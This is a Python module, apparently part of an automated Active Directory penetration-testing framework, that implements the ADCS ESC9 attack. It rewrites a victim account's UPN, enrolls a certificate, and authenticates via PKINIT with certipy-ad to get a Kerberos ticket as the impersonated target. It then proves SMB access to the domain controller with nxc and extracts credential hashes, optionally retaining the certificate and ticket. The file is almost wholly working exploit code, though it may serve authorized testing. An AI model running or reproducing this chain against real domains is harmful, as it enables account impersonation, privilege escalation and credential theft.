"""ESC9 A-to-B UPN rewrite followed by target-bound PKINIT and SMB proof."""
from __future__ import annotations

import re
from pathlib import Path

from .. import netresolve
from ..recommend import values
from ._reveal_common import pkinit_hashes
from .adcs_esc1 import ADCSESC1Executor, _RE_NXC_AUTH_OK, _RE_NXC_PWNED
from .adcs_esc10 import _SAN_UPN
from .adcs_esc10_rewrite import ADCSESC10AccountRewriteExecutor
from .base import StepRecord, redact_argv


_PRINCIPAL = re.compile(r"Using principal:\s*['\"]?([^'\"\s]+)", re.I)
_NO_SID = re.compile(r"Certificate has no object SID", re.I)
_SECURITY_SID = re.compile(r"Security Extension SID:\s*['\"]?S-1-", re.I)
_SAN_URL_SID = re.compile(r"SAN URL SID:\s*['\"]?S-1-", re.I)
_GOT_TGT = re.compile(r"\bGot TGT\b", re.I)


class ADCSESC9AccountRewriteExecutor(ADCSESC10AccountRewriteExecutor):
    technique = "ADCS-ESC9-ACCOUNT-REWRITE"
    mapping_method = "pkinit"
    recovers_credentials = True
    verified_recipe = True  # operator CLI receipt scored with clean fixture rollback
    recipe_ref = ("ESC9 NoSecurityExtension template with A-to-B UPN rewrite: "
                  "B enrolls, A restores B's UPN, target-bound PKINIT issues "
                  "a ticket used for SMB access, then key material is cleaned "
                  "or explicitly retained")

    def param_specs(self, ctx, finding):
        specs = super().param_specs(ctx, finding)
        for spec in specs:
            if spec.name == "template":
                spec.recommended = (finding.entity or {}).get("template") or ""
                spec.description = ("Client-authentication template with the "
                                    "NoSecurityExtension flag, enrollable by B.")
        return specs

    def steps_preview(self, ctx, finding, params):
        v = values(params)
        return [
            f"account A reads and temporarily changes {v['account']}'s UPN to the target",
            f"account B requests a certificate from {v['ca']} / {v['template']}",
            "require the issued certificate to have the target UPN and no object SID",
            "account A restores B's original UPN with read-back",
            "certipy-ad auth -pfx *** (target-bound PKINIT TGT)",
            "nxc smb <scoped-DC> --use-kcache (ticket-backed proof)",
            ("RETAIN: store proved PFX and ticket privately"
             if ctx.config.retain_access else
             "ROLLBACK: destroy issued PFX and ticket"),
        ]

    def _issued_certificate_matches(self, output, target_upn):
        return bool(_NO_SID.search(output) and not _SECURITY_SID.search(output))

    def _prove_certificate(self, ctx, v, pfx, target_upn, out_dir, steps, errors, artifact):
        cfg = ctx.config
        target_sam = self._sam(v["impersonate"])
        argv = ["certipy-ad", "auth", "-pfx", pfx, "-dc-ip", cfg.dc_ip,
                "-username", target_sam, "-domain", cfg.domain]
        res = ctx.runner.run(argv, timeout=cfg.tool_timeout_s, cwd=str(out_dir))
        output = (res.stdout or "") + (res.stderr or "")
        san = _SAN_UPN.search(output)
        principal = _PRINCIPAL.search(output)
        ccache = self._parse_ccache(output, out_dir)
        target_bound = bool(
            res.returncode == 0 and san and principal and _GOT_TGT.search(output)
            and san.group(1).casefold() in {target_upn.casefold(), target_sam.casefold()}
            and principal.group(1).casefold() == target_upn.casefold()
            and not _SECURITY_SID.search(output)
            and not _SAN_URL_SID.search(output)
            and ccache and Path(ccache).is_file() and Path(ccache).stat().st_size)
        steps.append(StepRecord("pkinit_auth", target_bound, redact_argv(argv), res.returncode))
        if not target_bound:
            errors.append("pkinit_target_mapping_not_proved")
            return False, ccache, f"mapped via PKINIT to {target_upn}"
        ctx._pending_teardown["ccache"] = ccache
        nxc_argv = ["nxc", "smb", cfg.dc_ip, "--use-kcache",
                    *netresolve.nxc_kerberos_flags(cfg)]
        nxc = ctx.runner.run(nxc_argv, timeout=cfg.tool_timeout_s,
                             env={"KRB5CCNAME": ccache}, cwd=str(out_dir))
        nxc_output = (nxc.stdout or "") + (nxc.stderr or "")
        ticket_ok = (nxc.returncode == 0 and bool(
            _RE_NXC_PWNED.search(nxc_output) or _RE_NXC_AUTH_OK.search(nxc_output)))
        steps.append(StepRecord("ticket_access", ticket_ok,
                                redact_argv(nxc_argv), nxc.returncode))
        if not ticket_ok:
            errors.append("ticket_access_not_proved")
        if ticket_ok:
            artifact.setdefault("_reveal", []).extend(
                pkinit_hashes(self.technique, target_sam, output))
        return ticket_ok, ccache, (f"mapped via PKINIT to {target_upn} and used "
                                   f"the ticket for SMB access to {cfg.dc_ip}")

    def _retain_proved_material(self, ctx, principal, pfx, ccache):
        return ADCSESC1Executor._retained_credentials(self, ctx, principal, pfx, ccache)
